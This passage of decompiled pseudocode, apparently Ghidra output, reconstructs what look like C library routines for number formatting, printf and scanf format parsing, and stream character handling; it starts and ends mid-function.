         (((*(int *)(param_1 + 10) == *(int *)(param_1 + 8) && ((uVar1 & 2) == 0)) ||
          (iVar3 = (*(code *)PTR_FUN_00469128)(param_1,0,2 - (uint)((uVar1 & 0x400) == 0)),
          iVar3 == 0)))) {
        uVar4 = *(undefined4 *)(param_1 + 4);
        *param_1 = *param_1 & 0xfffc;
        *(undefined4 *)(param_1 + 10) = uVar4;
        *(undefined4 *)(param_1 + 0xc) = uVar4;
        *(undefined4 *)(param_1 + 8) = uVar4;
        goto LAB_00414bf4;
      }
      goto LAB_00414b70;
    }
  }
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar2 = 9;
LAB_00414b70:
  *param_1 = *param_1 | 8;
  return 0xffffffff;
}

// ---- FUN_00414c40 @ 00414c40 ----

ulonglong FUN_00414c40(uint param_1,ulonglong *param_2,int param_3)

{
  uint uVar1;
  
  if (param_3 < 0) {
    if ((param_1 & 0x800) == 0) {
      uVar1 = *(uint *)param_2;
      if (param_1 == 0x100) {
        uVar1 = (uint)(char)uVar1;
      }
      if (param_1 == 0x200) {
        uVar1 = (uint)(short)uVar1;
      }
      return (longlong)(int)uVar1;
    }
  }
  else if ((param_1 & 0x800) == 0) {
    uVar1 = *(uint *)param_2;
    if (param_1 == 0x100) {
      uVar1 = uVar1 & 0xff;
    }
    if (param_1 == 0x200) {
      uVar1 = uVar1 & 0xffff;
    }
    return (ulonglong)uVar1;
  }
  return *param_2;
}

// ---- FUN_00414cd0 @ 00414cd0 ----

void FUN_00414cd0(undefined4 *param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  if (param_2 == 0x100) {
    *(char *)param_1 = (char)param_4;
    return;
  }
  if (param_2 == 0x800) {
    param_1[1] = param_4;
    *param_1 = param_3;
    return;
  }
  if (param_2 == 0x200) {
    *(short *)param_1 = (short)param_4;
    return;
  }
  *param_1 = param_4;
  return;
}

// ---- FUN_00414d20 @ 00414d20 ----

undefined1 *
FUN_00414d20(undefined1 *param_1,undefined4 param_2,uint param_3,uint param_4,uint param_5,
            int param_6)

{
  int iVar1;
  bool bVar2;
  undefined1 *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  if (((int)param_5 < 0) && (param_5 = -param_5, (int)param_3 < 0)) {
    param_4 = -param_4;
    param_3 = -(uint)(param_4 != 0) - param_3;
    bVar2 = true;
  }
  else {
    bVar2 = false;
  }
  uVar5 = 0xffffffff / param_5;
  if (param_5 == 0) {
    trap(0x1c00);
  }
  uVar4 = 0xffffffffU % param_5 + 1;
  *param_1 = 0;
  if (uVar4 == param_5) {
    uVar5 = uVar5 + 1;
    uVar4 = 0;
  }
  do {
    puVar3 = param_1;
    if (param_3 == 0) {
      uVar6 = param_4 / param_5;
      if (param_5 == 0) {
        trap(0x1c00);
      }
    }
    else {
      if (param_5 == 0) {
        trap(0x1c00);
      }
      uVar6 = param_4 / param_5;
      if (param_5 == 0) {
        trap(0x1c00);
      }
      param_4 = param_4 % param_5 + uVar4 * (param_3 % param_5);
      if (param_5 == 0) {
        trap(0x1c00);
      }
      uVar6 = uVar6 + uVar5 * (param_3 % param_5) + param_4 / param_5;
      param_3 = param_3 / param_5;
    }
    param_4 = param_4 % param_5;
    param_1 = puVar3 + -1;
    iVar1 = param_4 + 0x30;
    if (9 < param_4) {
      iVar1 = param_4 + param_6;
    }
    *param_1 = (char)((uint)(iVar1 * 0x1000000) >> 0x18);
    param_4 = uVar6;
  } while (uVar6 != 0 || param_3 != 0);
  if (bVar2) {
    param_1 = puVar3 + -2;
    *param_1 = 0x2d;
  }
  return param_1;
}

// ---- FUN_00414e80 @ 00414e80 ----
int FUN_00414e80(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                int *param_5,code *param_6)

{
  int *piVar1;
  int iVar2;
  double dVar3;
  char cVar4;
  char *pcVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  char *pcVar9;
  uint uVar10;
  bool bVar12;
  int *piVar11;
  char *pcVar13;
  char *pcVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  double dVar18;
  double dVar19;
  double dVar20;
  double dVar21;
  uint in_fcsr;
  char local_a8 [4];
  char local_a4 [14];
  char local_96 [7];
  char acStack_8f [16];
  char acStack_7f [3];
  int local_7c;
  uint local_78;
  char *local_74;
  undefined4 local_70;
  int local_6c;
  char *local_68;
  int local_64;
  char *local_60;
  char *local_5c;
  int local_58;
  int local_54;
  undefined *local_50;
  int local_4c [13];
  
  uVar15 = (uint)*(char *)((int)param_5 + 0xb);
  local_a4[2] = 'e';
  dVar21 = (double)CONCAT44(param_3,param_4);
  iVar17 = param_5[1];
  iVar16 = *param_5;
  if ((uVar15 | 0x20) == 0x61) {
    uVar15 = (int)((uVar15 + 6) * 0x1000000) >> 0x18;
  }
  if (iVar16 < 0) {
    iVar16 = 6;
  }
  local_a8[0] = '\0';
  if ((param_5[3] & 2U) == 0) {
    cVar4 = ' ';
    if ((param_5[3] & 1U) != 0) goto LAB_00414f1c;
  }
  else {
    cVar4 = '+';
LAB_00414f1c:
    local_a8[0] = cVar4;
  }
  local_a8[1] = 0;
  local_68 = (char *)0x0;
  if (dVar21 == 0.0) {
    if (0.0 <= *(double *)(PTR_LAB_00468b50 + 10000) / dVar21) {
      pcVar14 = (char *)0xffffffff;
    }
    else {
      pcVar14 = (char *)0xffffffff;
      local_a8[0] = '-';
    }
  }
  else {
    dVar20 = dVar21;
    if (dVar21 < 0.0) {
      local_a8[0] = '-';
      dVar20 = -dVar21;
    }
    if (dVar20 == dVar20 * *(double *)(PTR_LAB_00468b50 + 0x2718)) {
      param_5[4] = 0x20;
      local_70 = 0x70;
      local_6c = 3;
      if ((int)uVar15 < 0x61) {
        local_68 = (char *)0x4;
      }
      piVar11 = &local_64;
      local_68 = PTR_LAB_00468b50 + (int)local_68 + 0x2750;
LAB_004155c0:
      piVar7 = &local_6c;
      goto LAB_004155c4;
    }
    pcVar14 = (char *)0x8;
    iVar8 = 9;
    iVar6 = 0x100;
    dVar21 = dVar20;
    do {
      iVar8 = iVar8 + -1;
      if (dVar20 < *(double *)(PTR_LAB_00468b50 + 0x2720)) {
        dVar18 = dVar21 * *(double *)(PTR_LAB_00468b50 + iVar8 * 8 + 0x2768);
        if (dVar18 < *(double *)(PTR_LAB_00468b50 + 0x2728)) {
          iVar2 = -iVar6;
          goto LAB_004150c8;
        }
      }
      else {
        dVar18 = dVar21 / *(double *)(PTR_LAB_00468b50 + iVar8 * 8 + 0x2768);
        iVar2 = iVar6;
        if (*(double *)(PTR_LAB_00468b50 + 0x2720) <= dVar18) {
LAB_004150c8:
          pcVar14 = pcVar14 + iVar2;
          dVar21 = dVar18;
        }
      }
      iVar6 = iVar6 >> 1;
    } while (iVar8 != 0);
    if (*(double *)(PTR_LAB_00468b50 + 0x2728) <= dVar21) {
      pcVar14 = pcVar14 + 1;
      dVar21 = dVar21 / *(double *)(PTR_LAB_00468b50 + 0x2730);
    }
  }
  pcVar13 = local_96 + 6;
  iVar6 = 0;
  dVar20 = *(double *)(PTR_LAB_00468b50 + 0x2738);
  dVar18 = *(double *)(PTR_LAB_00468b50 + 0x2740);
  dVar3 = *(double *)(PTR_LAB_00468b50 + 0x2728);
  do {
    if (dVar21 < dVar20) {
      if ((((in_fcsr & 0xff7fffff | 3) ^ 2) & 3) == 0) {
        dVar19 = ROUND(dVar21);
      }
      else {
        dVar19 = FLOOR(dVar21);
      }
      uVar10 = (uint)dVar19;
    }
    else {
      dVar19 = dVar21 - dVar20;
      if ((((in_fcsr & 0xff7fffff | 3) ^ 2) & 3) == 0) {
        dVar19 = ROUND(dVar19);
      }
      else {
        dVar19 = FLOOR(dVar19);
      }
      uVar10 = (int)dVar19 | 0x80000000;
    }
    dVar19 = (double)(int)uVar10;
    if ((int)uVar10 < 0) {
      dVar19 = dVar19 + dVar18;
    }
    pcVar13 = pcVar13 + 9;
    dVar21 = (dVar21 - dVar19) * dVar3;
    iVar8 = 0;
    do {
      iVar8 = iVar8 + 1;
      pcVar13[-iVar8] = (char)uVar10 + (char)(uVar10 / 10) * -10 + '0';
      uVar10 = uVar10 / 10;
    } while (iVar8 < 9);
    iVar6 = iVar6 + 1;
  } while (iVar6 == 1);
  if ((int)uVar15 < 0x61) {
    local_a4[2] = 'E';
    uVar15 = (int)((uVar15 + 0x20) * 0x1000000) >> 0x18;
  }
  if ((uVar15 == 0x67) && (iVar16 != 0)) {
    iVar16 = iVar16 + -1;
  }
  iVar6 = iVar16;
  if ((uVar15 == 0x66) && (iVar6 = iVar16 + (int)pcVar14, iVar16 + (int)pcVar14 < -1)) {
    (*(code *)PTR_FUN_00469208)(local_96 + 4,0x30,0x11);
    iVar6 = -1;
    pcVar14 = (char *)0xffffffff;
  }
  local_96[5] = 0x30;
  local_96[4] = 0;
  if (iVar6 < 0x11) {
    pcVar13 = acStack_8f + iVar6;
    bVar12 = '4' < acStack_8f[iVar6];
  }
  else {
    pcVar13 = acStack_7f;
    bVar12 = false;
  }
  do {
    do {
      pcVar13 = pcVar13 + -1;
      cVar4 = bVar12 + *pcVar13;
      *pcVar13 = cVar4;
    } while (cVar4 == '0');
  } while ('9' < cVar4);
  pcVar5 = local_96 + 5;
  if (pcVar5 < pcVar13) {
    pcVar5 = local_96 + 6;
  }
  else {
    pcVar14 = pcVar14 + 1;
    pcVar13 = pcVar5;
  }
  pcVar13[1] = '\0';
  uVar10 = uVar15;
  if (((uVar15 == 0x67) && (uVar10 = 0x67, -5 < (int)pcVar14)) && ((int)pcVar14 <= iVar6)) {
    iVar16 = iVar6 - (int)pcVar14;
    uVar10 = 0x66;
  }
  pcVar9 = (char *)0x0;
  if ((uVar10 == 0x66) && (pcVar9 = pcVar14, (int)pcVar14 < 0)) {
    pcVar5 = pcVar5 + -1;
    *pcVar5 = '0';
  }
  local_6c = 1;
  local_68 = local_a4;
  local_70 = 0xb0;
  local_a4[0] = *pcVar5;
  pcVar5 = pcVar5 + 1;
  local_a4[1] = 0;
  pcVar13 = pcVar13 + (1 - (int)pcVar5);
  if ((int)pcVar9 < 0) {
LAB_0041541c:
    piVar11 = &local_64;
  }
  else {
    local_64 = 0x70;
    local_5c = pcVar5;
    if ((int)pcVar9 < (int)pcVar13) {
      if ((int)pcVar9 < 1) {
        pcVar9 = (char *)0xffffffff;
        goto LAB_0041541c;
      }
      pcVar13 = pcVar13 + -(int)pcVar9;
      local_60 = pcVar9;
      pcVar5 = pcVar5 + (int)pcVar9;
      piVar11 = &local_58;
      pcVar9 = (char *)0xffffffff;
    }
    else {
      local_60 = pcVar13;
      if ((int)pcVar9 - (int)pcVar13 < 1) {
        pcVar9 = (char *)0xffffffff;
        piVar11 = &local_58;
        pcVar13 = (char *)0x0;
      }
      else {
        local_54 = (int)pcVar9 - (int)pcVar13;
        pcVar9 = (char *)0xffffffff;
        piVar11 = local_4c;
        pcVar13 = (char *)0x0;
        local_58 = 0xb0;
        local_50 = PTR_LAB_00468b50 + 0x2753;
      }
    }
  }
  if ((((param_5[3] & 0x10U) != 0) || (pcVar13 != (char *)0x0)) ||
     ((uVar15 != 0x67 && (0 < iVar16)))) {
    *piVar11 = 0x70;
    piVar11[1] = 1;
    piVar11[2] = (int)(PTR_LAB_00468b50 + 0x2760);
    piVar11 = piVar11 + 3;
  }
  pcVar9 = pcVar9 + 1;
  if (pcVar9 != (char *)0x0) {
    *piVar11 = 0xb0;
    piVar11[1] = -(int)pcVar9;
    piVar11[2] = (int)(PTR_LAB_00468b50 + 0x2753);
    piVar11 = piVar11 + 3;
  }
  if (pcVar13 != (char *)0x0) {
    *piVar11 = 0x70;
    piVar11[2] = (int)pcVar5;
    piVar11[1] = (int)pcVar13;
    piVar11 = piVar11 + 3;
  }
  if (((uVar15 != 0x67) || ((param_5[3] & 0x10U) != 0)) && ((int)pcVar13 - (int)pcVar9 < iVar16)) {
    *piVar11 = 0xb0;
    piVar11[1] = iVar16 - ((int)pcVar13 - (int)pcVar9);
    piVar11[2] = (int)(PTR_LAB_00468b50 + 0x2753);
    piVar11 = piVar11 + 3;
  }
  piVar7 = &local_6c;
  if (uVar10 != 0x66) {
    cVar4 = '+';
    if ((int)pcVar14 < 0) {
      pcVar14 = (char *)-(int)pcVar14;
      cVar4 = '-';
    }
    local_96[3] = 0;
    pcVar13 = local_96 + 3;
    iVar16 = 2;
    do {
      iVar6 = (int)((ulonglong)((longlong)(int)pcVar14 * 0x66666667) >> 0x20);
      pcVar5 = pcVar14;
      while( true ) {
        pcVar9 = pcVar13;
        iVar16 = iVar16 + 1;
        pcVar13 = pcVar9 + -1;
        pcVar14 = (char *)((iVar6 >> 2) - ((int)pcVar5 >> 0x1f));
        *pcVar13 = (char)pcVar5 + (char)pcVar14 * -10 + '0';
        if (iVar16 < 4) break;
        iVar6 = (int)((ulonglong)((longlong)(int)pcVar14 * 0x66666667) >> 0x20);
        pcVar5 = pcVar14;
        if (pcVar14 == (char *)0x0) {
          pcVar9[-3] = local_a4[2];
          pcVar9[-2] = cVar4;
          *piVar11 = 0x70;
          piVar11[1] = iVar16;
          piVar11[2] = (int)(pcVar9 + -3);
          piVar11 = piVar11 + 3;
          goto LAB_004155c0;
        }
      }
    } while( true );
  }
LAB_004155c4:
  do {
    iVar16 = *piVar7;
    piVar7 = piVar7 + 3;
    iVar17 = iVar17 - iVar16;
  } while (piVar7 < piVar11);
  local_78 = (uint)(local_a8[0] != '\0');
  iVar17 = iVar17 - local_78;
  local_74 = local_a8;
  local_7c = 0xa0;
  if (0 < iVar17) {
    if ((param_5[3] & 8U) == 0) {
      if (param_5[4] == 0x30) {
        local_6c = local_6c + iVar17;
      }
      else {
        local_78 = local_78 + iVar17;
      }
    }
    else {
      *piVar11 = 0xa0;
      piVar11[1] = iVar17;
      piVar11[2] = (int)(PTR_LAB_00468b50 + 0x2753);
      piVar11 = piVar11 + 3;
    }
  }
  iVar17 = 0;
  piVar7 = &local_7c;
  do {
    iVar16 = (*param_6)(param_1,*piVar7,piVar7[1],piVar7[2]);
    piVar1 = piVar7 + 1;
    piVar7 = piVar7 + 3;
    iVar17 = iVar17 + iVar16;
    if (iVar16 != *piVar1) {
      return -1;
    }
  } while (piVar7 < piVar11);
  return iVar17;
}

// ---- FUN_004156d0 @ 004156d0 ----

int FUN_004156d0(undefined4 *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  undefined1 local_18 [4];
  undefined4 local_14;
  
  iVar4 = param_1[4] + -1;
  param_1[4] = iVar4;
  if (iVar4 < 0) {
    iVar3 = -1;
    *(byte *)((int)param_1 + 0x19) = *(byte *)((int)param_1 + 0x19) | 2;
  }
  else {
    iVar3 = -3;
    param_1[4] = 0x7fffffff;
    do {
      iVar1 = (*(code *)PTR_FUN_004690e4)(param_1);
      if (iVar1 < 0) break;
      local_18[0] = (undefined1)*param_1;
      iVar3 = (*(code *)PTR_FUN_00468f20)(&local_14,local_18,1,param_1 + 7);
      if (-1 < iVar3) goto LAB_00415798;
    } while (iVar3 == -2);
    local_14 = 0xffffffff;
    if (iVar3 == -3) {
      iVar3 = -1;
LAB_00415798:
      param_1[9] = local_14;
    }
    else {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar2 = 0x58;
      *(undefined1 *)((int)param_1 + 0x1b) = 1;
    }
    param_1[4] = iVar4;
  }
  return iVar3;
}

// ---- FUN_004157e8 @ 004157e8 ----

int FUN_004157e8(ushort *param_1,byte *param_2,undefined4 *param_3)

{
  bool bVar1;
  bool bVar2;
  char cVar3;
  undefined4 uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  byte bVar8;
  byte *pbVar9;
  uint *puVar10;
  uint unaff_s5;
  char cVar11;
  int iVar12;
  uint uStack_208;
  undefined1 auStack_204 [16];
  int local_1f4;
  undefined4 local_1f0;
  int local_1ec;
  int local_1e8;
  int local_1e4;
  undefined4 local_1e0;
  undefined1 local_1dc;
  byte local_1db;
  char local_1d9;
  undefined4 local_1d8;
  uint local_1d0;
  undefined *local_1c8;
  undefined4 local_1c4;
  undefined4 local_1b8;
  uint auStack_1b4 [17];
  undefined4 local_170 [9];
  int local_14c;
  int local_148;
  uint *local_144;
  byte *local_140;
  int local_13c;
  undefined4 local_138;
  uint local_134;
  int local_130;
  byte local_12c;
  undefined1 local_12b;
  char acStack_128 [93];
  char local_cb;
  
  local_14c = -1;
  (*(code *)PTR_FUN_00469208)(local_170,0,0x24);
  iVar12 = *(int *)(param_1 + 0x1a);
  if (iVar12 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_204,PTR_FUN_00469164,param_1 + 0x1c);
    (*(code *)PTR_FUN_0046934c)(param_1 + 0x1c);
  }
  (*(code *)PTR_FUN_00468fb0)(&local_1f4,param_1);
  bVar2 = true;
  local_1c8 = PTR_LAB_00468b60 + 0x60b8;
  local_1dc = *(undefined1 *)(local_1ec + 3);
  local_13c = 0;
  local_1b8 = local_1c4;
  do {
    if (*param_2 == 0) break;
    local_1db = local_1db & 1;
    local_1e4 = 0x7fffffff;
    local_130 = 0x7fffffff;
    local_12c = 1;
    local_12b = 0;
    pbVar9 = param_2;
    if ((*(ushort *)((uint)*param_2 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) == 0) {
      if (*param_2 == 0x25) {
        param_2 = param_2 + 1;
        if (*param_2 == 0x25) {
          local_134 = 0x16;
        }
        else {
          local_140 = param_2;
          iVar5 = (*(code *)PTR_FUN_00469358)(local_170);
          if (iVar5 < 0) break;
          param_2 = param_2 + iVar5;
          if (local_12c != 0) {
            if (local_14c == -2) {
              local_144 = (uint *)*param_3;
              param_3 = param_3 + 1;
            }
            else {
              while( true ) {
                iVar5 = local_14c + 1;
                if (local_148 <= local_14c) break;
                uVar4 = *param_3;
                local_14c = iVar5;
                param_3 = param_3 + 1;
                local_170[iVar5] = uVar4;
              }
              local_144 = (uint *)local_170[local_148];
            }
          }
        }
        if ((0x2d0001 >> (local_134 & 0x1f) & 1U) == 0) goto LAB_00415a20;
        goto LAB_00415a90;
      }
LAB_00415f88:
      local_1e4 = local_130;
      uVar6 = (*(code *)PTR_FUN_004690e4)(&local_1f4);
      if (uVar6 != *param_2) {
        (*(code *)PTR_FUN_004690f0)(&local_1f4);
        break;
      }
    }
    else {
      do {
        param_2 = pbVar9;
        pbVar9 = param_2 + 1;
      } while ((*(ushort *)((uint)param_2[1] * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0);
      local_134 = 0x17;
LAB_00415a20:
      do {
        iVar5 = (*(code *)PTR_FUN_004690e4)(&local_1f4);
        if (iVar5 < 0) break;
      } while ((*(ushort *)(local_1f4 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0);
      (*(code *)PTR_FUN_004690f0)(&local_1f4);
      if (local_134 != 0x17) {
LAB_00415a90:
        local_1e4 = local_130;
        if (local_130 == 0) break;
        if (local_134 == 0x16) goto LAB_00415f88;
        if (local_134 == 0) {
          if (local_12c != 0) {
            (*(code *)PTR_FUN_00469004)(local_144,local_138,local_1e8 >> 0x1f,local_1e8);
          }
        }
        else if ((int)local_134 < 0x10) {
          iVar5 = (*(code *)PTR_FUN_00468d48)(local_170,&local_1f4);
          if (iVar5 != -1) {
            bVar2 = false;
          }
          if (iVar5 < 0) break;
        }
        else {
          if ((int)local_134 < 0x12) {
LAB_00415d90:
            if ((int)local_134 < 0x10) break;
            local_1d8 = 0;
            puVar10 = local_144;
            if (local_12c == 0) {
              puVar10 = &uStack_208;
            }
            if (local_134 == 0x10) {
              if (local_1e4 == 0x7fffffff) {
                local_1e4 = 1;
              }
              while (iVar5 = (*(code *)(PTR_LAB_00468b60 + 0x56d0))(&local_1f4), -1 < iVar5) {
                bVar2 = false;
                *puVar10 = local_1d0;
                puVar10 = puVar10 + local_12c;
              }
LAB_00415e30:
              (*(code *)PTR_FUN_004690f0)(&local_1f4);
              if (0 < local_1e4) break;
            }
            else {
              if (local_134 == 0x11) {
                bVar1 = true;
                while (iVar5 = (*(code *)(PTR_LAB_00468b60 + 0x56d0))(&local_1f4), -1 < iVar5) {
                  bVar2 = false;
                  if ((local_1d0 < 0x100) &&
                     ((*(ushort *)(local_1d0 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0)) break;
                  *puVar10 = local_1d0;
                  bVar1 = false;
                  puVar10 = puVar10 + local_12c;
                }
              }
              else {
                bVar1 = true;
                while (iVar5 = (*(code *)(PTR_LAB_00468b60 + 0x56d0))(&local_1f4), -1 < iVar5) {
                  bVar2 = false;
                  if (local_1d0 < 0x100) {
                    if (acStack_128[local_1d0] == '\0') {
LAB_00415f50:
                      bVar2 = false;
                      break;
                    }
                  }
                  else if (unaff_s5 != 0) goto LAB_00415f50;
                  *puVar10 = local_1d0;
                  bVar1 = false;
                  puVar10 = puVar10 + local_12c;
                }
              }
              (*(code *)PTR_FUN_004690f0)(&local_1f4);
              if ((bVar1) || (local_1d9 != '\0')) break;
              *puVar10 = 0;
            }
          }
          else {
            puVar10 = auStack_1b4;
            if (local_12c != 0) {
              puVar10 = local_144;
            }
            if (local_134 == 0x13) {
              if (local_130 == 0x7fffffff) {
                local_1e4 = 1;
              }
              while (iVar5 = (*(code *)PTR_FUN_004690e4)(&local_1f4), -1 < iVar5) {
                bVar2 = false;
                *(char *)puVar10 = (char)local_1f4;
                puVar10 = (uint *)((int)puVar10 + (uint)local_12c);
              }
              goto LAB_00415e30;
            }
            if (local_134 == 0x14) {
              bVar1 = true;
              while ((iVar5 = (*(code *)PTR_FUN_004690e4)(&local_1f4), -1 < iVar5 &&
                     ((*(ushort *)(local_1f4 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) == 0))) {
                *(char *)puVar10 = (char)local_1f4;
                bVar2 = false;
                puVar10 = (uint *)((int)puVar10 + (uint)local_12c);
                bVar1 = false;
              }
            }
            else {
              bVar1 = param_2[1] == 0x5e;
              pbVar9 = param_2 + 1;
              if (bVar1) {
                pbVar9 = param_2 + 2;
              }
              param_2 = pbVar9;
              uVar6 = (uint)bVar1;
              (*(code *)PTR_FUN_00469208)(acStack_128,uVar6,0x100);
              bVar8 = *param_2;
              unaff_s5 = uVar6 ^ 1;
              cVar11 = (char)unaff_s5;
              cVar3 = cVar11;
              if (bVar8 != 0x5d) goto LAB_00415cec;
              while( true ) {
                local_cb = cVar3;
                param_2 = param_2 + 1;
                bVar8 = *param_2;
LAB_00415cec:
                if (bVar8 == 0x5d) break;
                if (bVar8 == 0) goto LAB_00415fcc;
                if (bVar8 == 0x2d) {
                  pbVar9 = param_2 + 1;
                  if ((param_2[1] != 0x5d) && (param_2[-1] < param_2[1])) {
                    uVar6 = (uint)param_2[-1];
                    do {
                      uVar7 = uVar6 + 1;
                      acStack_128[uVar6 + 1] = cVar11;
                      param_2 = pbVar9;
                      uVar6 = uVar7;
                    } while ((int)uVar7 < (int)(uint)*pbVar9);
                  }
                }
                acStack_128[*param_2] = cVar11;
                cVar3 = local_cb;
              }
              bVar1 = true;
              if (local_134 == 0x12) goto LAB_00415d90;
              while ((iVar5 = (*(code *)PTR_FUN_004690e4)(&local_1f4), -1 < iVar5 &&
                     (bVar2 = false, acStack_128[local_1f4] != '\0'))) {
                *(char *)puVar10 = (char)local_1f4;
                bVar1 = false;
                puVar10 = (uint *)((int)puVar10 + (uint)local_12c);
              }
            }
            (*(code *)PTR_FUN_004690f0)(&local_1f4);
            if (bVar1) break;
            *(undefined1 *)puVar10 = 0;
          }
          local_13c = local_13c + (uint)local_12c;
        }
      }
    }
    param_2 = param_2 + 1;
  } while ((*param_1 & 8) == 0);
LAB_00415fcc:
  if (((*param_1 & 8) != 0) || (((*param_2 != 0 && (bVar2)) && ((*param_1 & 4) != 0)))) {
    local_13c = -1;
  }
  if ((local_1db & 1) != 0) {
    (*(code *)PTR_FUN_00468dec)(local_1f0,local_1ec);
    if (local_1e8 == 0) {
      *(undefined4 *)(local_1ec + 0x28) = local_1e0;
    }
    else {
      *(undefined4 *)(local_1ec + 0x28) = 0;
    }
  }
  if (iVar12 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_204,1);
  }
  return local_13c;
}

// ---- FUN_004160b8 @ 004160b8 ----

void FUN_004160b8(int param_1)

{
  (*(code *)PTR_FUN_0046900c)(*(undefined4 *)(param_1 + 8));
  return;
}

// ---- FUN_004160e0 @ 004160e0 ----

void FUN_004160e0(int param_1,ushort *param_2)

{
  undefined *puVar1;
  undefined4 uVar2;
  
  *(ushort **)(param_1 + 8) = param_2;
  *(undefined4 *)(param_1 + 0xc) = 0;
  *(undefined1 *)(param_1 + 0x19) = 0;
  uVar2 = 0;
  if ((*param_2 & 2) != 0) {
    uVar2 = *(undefined4 *)(param_2 + 0x14);
  }
  puVar1 = PTR_LAB_00468b50 + 0x27b0;
  *(undefined4 *)(param_1 + 0x38) = 0x2e;
  *(undefined4 *)(param_1 + 0x14) = uVar2;
  *(undefined **)(param_1 + 0x3c) = puVar1;
  *(undefined4 *)(param_1 + 0x34) = 1;
  *(undefined1 *)(param_1 + 0x1a) = 0;
  *(undefined1 *)(param_1 + 0x1b) = 0;
  *(undefined **)(param_1 + 0x30) = puVar1;
  return;
}

// ---- FUN_00416140 @ 00416140 ----

undefined4 FUN_00416140(undefined4 *param_1)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = param_1[4];
  *param_1 = 0xffffffff;
  param_1[4] = iVar1 + -1;
  if (iVar1 + -1 < 0) {
LAB_004161a0:
    uVar2 = 0xffffffff;
    *(byte *)((int)param_1 + 0x19) = *(byte *)((int)param_1 + 0x19) | 2;
  }
  else {
    if (*(char *)((int)param_1 + 0x19) == '\0') {
      iVar1 = (*(code *)param_1[0xb])();
      if (iVar1 == -1) goto LAB_004161a0;
      param_1[1] = iVar1;
    }
    else {
      *(undefined1 *)((int)param_1 + 0x19) = 0;
    }
    uVar2 = param_1[1];
    *param_1 = uVar2;
    param_1[3] = param_1[3] + 1;
  }
  return uVar2;
}

// ---- FUN_004161ec @ 004161ec ----

void FUN_004161ec(undefined4 *param_1)

{
  param_1[4] = param_1[4] + 1;
  if (*(char *)((int)param_1 + 0x19) == '\x02') {
    *(undefined1 *)((int)param_1 + 0x19) = 0;
    *param_1 = param_1[1];
    return;
  }
  if (*(char *)((int)param_1 + 0x19) == '\0') {
    *(undefined1 *)((int)param_1 + 0x19) = 1;
    param_1[3] = param_1[3] + -1;
  }
  return;
}

// ---- FUN_00416240 @ 00416240 ----

int FUN_00416240(int param_1)

{
  bool bVar1;
  undefined *puVar2;
  byte *pbVar3;
  char cVar5;
  undefined4 *puVar4;
  uint uVar6;
  byte *pbVar7;
  char *pcVar8;
  char *pcVar9;
  char *pcVar10;
  byte bVar12;
  int iVar11;
  int iVar13;
  char *pcVar14;
  
  pcVar14 = *(char **)(param_1 + 0x30);
  if ((byte)(*pcVar14 - 0x30U) < 10) {
    iVar13 = 0;
    iVar11 = 0;
    do {
      if (iVar13 < 0xccccccc) {
        iVar13 = iVar13 * 2 + iVar11 + (uint)**(byte **)(param_1 + 0x30) + -0x30;
        *(byte **)(param_1 + 0x30) = *(byte **)(param_1 + 0x30) + 1;
      }
      cVar5 = **(char **)(param_1 + 0x30);
      iVar11 = iVar13 << 3;
    } while ((byte)(cVar5 - 0x30U) < 10);
    if (cVar5 != '$') {
      if (*(int *)(param_1 + 0x24) < 0) {
        *(int *)(param_1 + 0x40) = iVar13;
        *(undefined4 *)(param_1 + 0x24) = 0xfffffffe;
LAB_00416414:
        pcVar8 = PTR_LAB_00468b50 + 0x27c4;
        cVar5 = *pcVar8;
        do {
          if (**(char **)(param_1 + 0x30) == cVar5) {
            *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
            break;
          }
          pcVar8 = pcVar8 + 1;
          cVar5 = *pcVar8;
        } while (cVar5 != '\0');
        if (((int)pcVar8 - (int)(PTR_LAB_00468b50 + 0x27c4) < 2) &&
           (**(char **)(param_1 + 0x30) == *pcVar8)) {
          *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
          pcVar8 = pcVar8 + 8;
        }
        puVar2 = PTR_LAB_00468b50;
        pcVar9 = PTR_LAB_00468b50 + 0x27d8;
        *(uint *)(param_1 + 0x38) = (uint)(byte)pcVar8[8] << 8;
        pcVar8 = pcVar9;
        do {
          pcVar10 = pcVar8 + 1;
          if (**(char **)(param_1 + 0x30) == *pcVar8) {
            iVar11 = (int)pcVar8 - (int)pcVar9;
            pbVar3 = puVar2 + 0x27f0;
            do {
              pbVar7 = pbVar3;
              pbVar3 = pbVar7 + 1;
            } while ((int)(uint)*pbVar7 < iVar11);
            if ((((int)*(uint *)(param_1 + 0x38) >> 8 | (uint)*(byte *)(param_1 + 0x45)) &
                ~(uint)*(ushort *)
                        (PTR_LAB_00468b50 + ((int)pbVar7 - (int)(puVar2 + 0x27f0)) * 2 + 0x27f8)) ==
                0) {
              if ((0x12 < iVar11) && ((*(uint *)(param_1 + 0x38) & 0x400) != 0)) {
                iVar11 = iVar11 + -3;
              }
              *(int *)(param_1 + 0x3c) = iVar11;
              return *(int *)(param_1 + 0x30) - (int)pcVar14;
            }
            break;
          }
          pcVar8 = pcVar10;
        } while (*pcVar10 != '\0');
      }
LAB_00416550:
      puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar4 = 0x16;
      return -1;
    }
    *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
    bVar1 = false;
  }
  else {
    iVar13 = 0;
    bVar1 = true;
  }
  do {
    bVar12 = 0x10;
    pcVar8 = PTR_LAB_00468b50 + 0x27c0;
    while( true ) {
      cVar5 = *pcVar8;
      pcVar8 = pcVar8 + 1;
